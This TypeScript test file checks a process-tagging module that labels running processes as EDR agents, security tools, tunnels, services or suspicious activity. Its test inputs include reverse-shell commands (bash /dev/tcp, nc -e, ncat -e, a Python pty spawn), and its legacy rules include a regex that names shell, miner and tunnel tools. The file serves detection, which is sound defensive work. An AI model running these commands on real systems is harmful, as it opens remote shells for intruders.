import assert from 'node:assert/strict';
import test from 'node:test';

import {
  DEFAULT_PROCESS_TAG_RULES,
  cloneDefaultProcessTagRules,
  compileProcessTagRules,
  formatProcessTagRuleLabel,
  isDefaultProcessTagRules,
  isLegacyDefaultProcessTagRules,
  matchProcessTags,
  normalizeProcessTagRules,
  validateProcessTagPattern,
  type ProcessTagRule,
} from './processTagRules.ts';

test('default process tag rules match AV/EDR, security tools, tunnels, remote, and services without language presets', () => {
  const compiled = compileProcessTagRules(DEFAULT_PROCESS_TAG_RULES);

  // Every built-in default rule compiles cleanly
  assert.equal(compiled.length, DEFAULT_PROCESS_TAG_RULES.length);
  assert.equal(
    DEFAULT_PROCESS_TAG_RULES.some((rule) => rule.category === 'runtime'),
    false
  );

  // Domestic & enterprise HIDS / EDR
  for (const sample of [
    { name: 'AliYunDun', command: '/usr/local/aegis/aegis_client/aegis_12_34/AliYunDun' },
    { name: 'MsMpEng.exe', command: 'C:\\ProgramData\\Microsoft\\Windows Defender\\MsMpEng.exe' },
    { name: 'cyserver.exe', command: 'C:\\Program Files\\Palo Alto Networks\\Traps\\cyserver.exe' },
    { name: 'HipsTray.exe', command: 'C:\\Program Files\\Huorong\\Sysdiag\\bin\\HipsTray.exe' },
    { name: 'CSFalconService.exe', command: 'C:\\Program Files\\CrowdStrike\\CSFalconService.exe' },
    { name: 'hmpalert.exe', command: 'C:\\Program Files\\HitmanPro.Alert\\hmpalert.exe' },
  ]) {
    const hits = matchProcessTags(sample, compiled);
    assert.equal(hits[0]?.id, 'builtin-hids', `expected HIDS match for ${sample.name}`);
    assert.equal(hits[0]?.tone, 'purple');
  }

  // Suspicious commands
  const suspicious = matchProcessTags(
    { name: 'bash', command: 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1' },
    compiled
  );
  assert.equal(suspicious[0]?.id, 'builtin-suspicious');
  assert.equal(suspicious[0]?.tone, 'danger');

  const ncReverseShell = matchProcessTags(
    { name: 'nc', command: 'nc -e /bin/sh 10.0.0.1 4444' },
    compiled
  );
  assert.equal(ncReverseShell[0]?.id, 'builtin-suspicious');

  const ncatReverseShell = matchProcessTags(
    { name: 'ncat', command: 'ncat -e /bin/bash 10.0.0.1 4444' },
    compiled
  );
  assert.equal(ncatReverseShell[0]?.id, 'builtin-suspicious');

  // Security tools
  const fscan = matchProcessTags({ name: 'fscan', command: './fscan -h 10.0.0.0/24' }, compiled);
  assert.equal(fscan[0]?.id, 'builtin-security-tools');

  const burp = matchProcessTags(
    { name: 'java', command: 'java -jar /opt/tools/burpsuite_pro.jar' },
    compiled
  );
  assert.deepEqual(
    burp.map((r) => r.id),
    ['builtin-security-tools']
  );

  // Tunnels, remote control, VPN
  const frp = matchProcessTags({ name: 'frpc', command: './frpc -c frpc.toml' }, compiled);
  assert.equal(frp[0]?.id, 'builtin-tunnel');

  const sunlogin = matchProcessTags({ name: 'SunloginClient.exe' }, compiled);
  assert.equal(sunlogin[0]?.id, 'builtin-remote');

  const vpn = matchProcessTags({ name: 'EasyConnect.exe' }, compiled);
  assert.equal(vpn[0]?.id, 'builtin-vpn');

  // Services: Web, DB, Container, Ops, VM
  const nginx = matchProcessTags({ name: 'nginx', command: 'nginx: worker process' }, compiled);
  assert.equal(nginx[0]?.id, 'builtin-web');

  const mssql = matchProcessTags({ name: 'sqlservr.exe' }, compiled);
  assert.equal(mssql[0]?.id, 'builtin-database');

  const kube = matchProcessTags(
    { name: 'kubelet', command: '/usr/bin/kubelet --config=...' },
    compiled
  );
  assert.equal(kube[0]?.id, 'builtin-container');

  const zabbix = matchProcessTags({ name: 'zabbix_agentd' }, compiled);
  assert.equal(zabbix[0]?.id, 'builtin-ops');

  const vmware = matchProcessTags({ name: 'vmtoolsd' }, compiled);
  assert.equal(vmware[0]?.id, 'builtin-vm');

  // Localized built-in label resolution
  const fakeTranslate = (key: string) =>
    key === 'settings.proc_tags_builtin_suspicious'
      ? '可疑行为'
      : key === 'settings.proc_tags_builtin_remote'
        ? '远程控制'
        : key;
  assert.equal(
    formatProcessTagRuleLabel(
      { id: 'builtin-suspicious', label: 'Suspicious', builtin: true },
      fakeTranslate as never
    ),
    '可疑行为'
  );
  assert.equal(
    formatProcessTagRuleLabel(
      { id: 'builtin-remote', label: 'Remote Control', builtin: true },
      fakeTranslate as never
    ),
    '远程控制'
  );
  assert.equal(
    formatProcessTagRuleLabel(
      { id: 'builtin-suspicious', label: 'Custom Suspicious', builtin: true },
      fakeTranslate as never
    ),
    'Custom Suspicious'
  );

  const rabbitmq = matchProcessTags({ name: 'beam.smp', command: 'rabbitmq-server' }, compiled);
  assert.deepEqual(
    rabbitmq.map((r) => r.id),
    ['builtin-middleware']
  );

  // Language runtimes stay untagged unless matched by a concrete service/tool rule
  const javaProc = matchProcessTags(
    { name: 'java', command: '/usr/lib/jvm/java-17/bin/java -Xmx2g -jar app.jar' },
    compiled
  );
  assert.deepEqual(javaProc, []);

  const nodeProc = matchProcessTags(
    { name: 'node', command: '/usr/local/bin/node server.js --port 3000' },
    compiled
  );
  assert.deepEqual(nodeProc, []);

  const phpProc = matchProcessTags({ name: 'php-fpm', command: 'php-fpm: pool www' }, compiled);
  assert.deepEqual(phpProc, []);

  const pyProc = matchProcessTags(
    { name: 'python3.11', command: '/usr/bin/python3.11 -m gunicorn app:app' },
    compiled
  );
  assert.deepEqual(
    pyProc.map((r) => r.id),
    ['builtin-web']
  );

  const dotnetProc = matchProcessTags(
    { name: 'dotnet', command: 'dotnet /srv/api/WebApp.dll' },
    compiled
  );
  assert.deepEqual(dotnetProc, []);

  const rubyProc = matchProcessTags({ name: 'ruby', command: 'ruby script.rb' }, compiled);
  assert.deepEqual(rubyProc, []);

  const perlProc = matchProcessTags({ name: 'perl', command: 'perl script.pl' }, compiled);
  assert.deepEqual(perlProc, []);

  // Benign system processes stay untagged
  const unrelated = matchProcessTags({ name: 'systemd', command: '/sbin/init' }, compiled);
  assert.deepEqual(unrelated, []);

  // Avoid false positive on normal words containing short vendor terms
  const benignArg = matchProcessTags(
    { name: 'myapp', command: '/opt/myapp --sense-mode=strict --http-timeout=30' },
    compiled
  );
  assert.deepEqual(benignArg, []);
});

test('multi-rule matches prioritize danger and warn tones ahead of info and service tags', () => {
  const compiled = compileProcessTagRules(DEFAULT_PROCESS_TAG_RULES);
  const aliyun = matchProcessTags(
    { name: 'AliYunDun', command: '/usr/local/aegis/aegis_client/AliYunDun' },
    compiled
  );
  assert.deepEqual(
    aliyun.map((r) => r.id),
    ['builtin-hids', 'builtin-cloud']
  );

  const suspicious = matchProcessTags(
    { name: 'python3', command: 'python3 -c "import socket,pty; pty.spawn(\'/bin/sh\')"' },
    compiled
  );
  assert.deepEqual(
    suspicious.map((r) => r.id),
    ['builtin-suspicious']
  );
});

test('validateProcessTagPattern rejects empty and invalid regexes and compile skips them safely', () => {
  assert.equal(validateProcessTagPattern('   ').valid, false);
  assert.equal(validateProcessTagPattern('[unclosed').valid, false);
  assert.equal(validateProcessTagPattern('nginx', true).valid, true);

  const mixed: ProcessTagRule[] = [
    {
      id: 'bad',
      label: 'Broken',
      pattern: '[unclosed',
      category: 'custom',
      tone: 'danger',
      caseSensitive: false,
      enabled: true,
    },
    {
      id: 'disabled',
      label: 'Disabled',
      pattern: 'nginx',
      category: 'custom',
      tone: 'info',
      caseSensitive: false,
      enabled: false,
    },
    {
      id: 'good',
      label: 'Nginx',
      pattern: 'nginx',
      category: 'custom',
      tone: 'success',
      caseSensitive: true,
      enabled: true,
    },
  ];
  const compiled = compileProcessTagRules(mixed);
  assert.equal(compiled.length, 1);
  assert.equal(compiled[0].rule.id, 'good');
  assert.equal(matchProcessTags({ name: 'NGINX', command: 'NGINX' }, compiled).length, 0);
  assert.equal(
    matchProcessTags({ name: 'nginx', command: 'nginx -g daemon off' }, compiled).length,
    1
  );
});

test('normalizeProcessTagRules preserves empty user arrays, detects defaults and legacy v1/v2 defaults', () => {
  const defaults = cloneDefaultProcessTagRules();
  assert.equal(isDefaultProcessTagRules(defaults), true);

  defaults[0].enabled = false;
  assert.equal(isDefaultProcessTagRules(defaults), false);

  assert.deepEqual(normalizeProcessTagRules([]), []);
  assert.equal(normalizeProcessTagRules(null).length, DEFAULT_PROCESS_TAG_RULES.length);

  const legacyV1: ProcessTagRule[] = [
    {
      id: 'builtin-hids',
      label: 'HIDS / EDR',
      pattern:
        '(?:^|[\\s/\\\\])(?:AliYunDun\\w*|aegis|YDService|YDLive|BaradAgent|sgagent|tat_agent|titanagent|qaxsafe|edr_agent|edr_monitor|falcon-sensor|osqueryd|wazuh-agent|auditd|sysmon|cbdaemon|sentinelone|qualys-cloud-agent|clamd|rkhunter)(?:[\\s./\\\\]|$)',
      category: 'hids',
      tone: 'danger',
      caseSensitive: false,
      enabled: true,
      builtin: true,
    },
    {
      id: 'builtin-suspicious',
      label: 'Suspicious',
      pattern:
        '(?:nc(?:at)?|socat)\\b.*(?:-e\\b|/bin/(?:ba)?sh)|/dev/tcp/|bash\\s+-i\\b|python[23]?\\s+-c\\s+.*(?:socket|pty)|xmrig|minerd|kinsing|kdevtmpfsi|(?:curl|wget)\\b.*\\|\\s*(?:ba)?sh\\b|(?:^|[\\s/\\\\])(?:\\./)?(?:frpc|frps|chisel|nps|npc|gost)(?:\\s|$)',
      category: 'suspicious',
      tone: 'warn',
      caseSensitive: false,
      enabled: true,
      builtin: true,
    },
    {
      id: 'builtin-java',
      label: 'Java',
      pattern: '(?:^|[\\s/\\\\])java(?:\\.exe)?(?:\\s|$)',
      category: 'runtime',
      tone: 'info',
      caseSensitive: false,
      enabled: true,
      builtin: true,
    },
    {
      id: 'builtin-php',
      label: 'PHP',
      pattern: '(?:^|[\\s/\\\\])php(?:[0-9.]+|-fpm|-cgi)?(?:\\.exe)?(?:\\s|$)',
      category: 'runtime',
      tone: 'purple',
      caseSensitive: false,
      enabled: true,
      builtin: true,
    },
    {
      id: 'builtin-nodejs',
      label: 'Node.js',
      pattern: '(?:^|[\\s/\\\\])(?:node|nodejs|deno|bun)(?:\\.exe)?(?:\\s|$)',
      category: 'runtime',
      tone: 'success',
      caseSensitive: false,
      enabled: true,
      builtin: true,
    },
    {
      id: 'builtin-python',
      label: 'Python',
      pattern: '(?:^|[\\s/\\\\])python(?:[23](?:\\.[0-9]+)?)?(?:\\.exe)?(?:\\s|$)',
      category: 'runtime',
      tone: 'info',
      caseSensitive: false,
      enabled: true,
      builtin: true,
    },
    {
      id: 'builtin-dotnet',
      label: '.NET',
      pattern: '(?:^|[\\s/\\\\])(?:dotnet|w3wp|iisexpress)(?:\\.exe)?(?:\\s|$)',
      category: 'runtime',
      tone: 'purple',
      caseSensitive: false,
      enabled: true,
      builtin: true,
    },
  ];
  assert.equal(isLegacyDefaultProcessTagRules(legacyV1), true);
  assert.equal(isDefaultProcessTagRules(legacyV1), false);

  const customizedLegacy = legacyV1.map((r) => ({ ...r }));
  customizedLegacy[0].enabled = false;
  assert.equal(isLegacyDefaultProcessTagRules(customizedLegacy), false);

  const defaultsById = new Map(DEFAULT_PROCESS_TAG_RULES.map((r) => [r.id, r]));
  const legacyV2: ProcessTagRule[] = [
    defaultsById.get('builtin-hids')!,
    defaultsById.get('builtin-suspicious')!,
    defaultsById.get('builtin-security-tools')!,
    defaultsById.get('builtin-tunnel')!,
    defaultsById.get('builtin-remote')!,
    defaultsById.get('builtin-vpn')!,
    defaultsById.get('builtin-cloud')!,
    defaultsById.get('builtin-web')!,
    defaultsById.get('builtin-database')!,
    defaultsById.get('builtin-container')!,
    defaultsById.get('builtin-mail-file')!,
    defaultsById.get('builtin-ops')!,
    defaultsById.get('builtin-vm')!,
    {
      id: 'builtin-java',
      label: 'Java',
      pattern: '(?:^|[\\s/\\\\])java(?:w|ws)?(?:\\.exe)?(?:\\s|$)',
      category: 'runtime',
      tone: 'info',
      caseSensitive: false,
      enabled: true,
      builtin: true,
    },
    {
      id: 'builtin-php',
      label: 'PHP',
      pattern: '(?:^|[\\s/\\\\])php(?:[0-9.]+|-fpm|-cgi)?(?:\\.exe)?(?:[\\s:]|$)',
      category: 'runtime',
      tone: 'purple',
      caseSensitive: false,
      enabled: true,
      builtin: true,
    },
    {
      id: 'builtin-nodejs',
      label: 'Node.js',
      pattern: '(?:^|[\\s/\\\\])(?:node|nodejs|deno|bun)(?:\\.exe)?(?:\\s|$)',
      category: 'runtime',
      tone: 'success',
      caseSensitive: false,
      enabled: true,
      builtin: true,
    },
    {
      id: 'builtin-python',
      label: 'Python',
      pattern: '(?:^|[\\s/\\\\])python(?:[23](?:\\.[0-9]+)?|w)?(?:\\.exe)?(?:\\s|$)',
      category: 'runtime',
      tone: 'info',
      caseSensitive: false,
      enabled: true,
      builtin: true,
    },
    {
      id: 'builtin-dotnet',
      label: '.NET',
      pattern: '(?:^|[\\s/\\\\])(?:dotnet|w3wp|iisexpress|smsvchost)(?:\\.exe)?(?:\\s|$)',
      category: 'runtime',
      tone: 'purple',
      caseSensitive: false,
      enabled: true,
      builtin: true,
    },
    {
      id: 'builtin-middleware',
      label: 'Middleware / MQ',
      pattern:
        '(?:^|[\\s/\\\\])(?:rabbitmq\\w*|kafka\\w*|zookeeper\\w*|beam\\.smp|ruby\\d*|perl\\d*)(?:\\.exe)?(?:[\\s:]|$)',
      category: 'runtime',
      tone: 'purple',
      caseSensitive: false,
      enabled: true,
      builtin: true,
    },
  ];
  assert.equal(isLegacyDefaultProcessTagRules(legacyV2), true);
  assert.equal(isDefaultProcessTagRules(legacyV2), false);

  const customizedLegacyV2 = legacyV2.map((r) => ({ ...r }));
  customizedLegacyV2[0].enabled = false;
  assert.equal(isLegacyDefaultProcessTagRules(customizedLegacyV2), false);
});
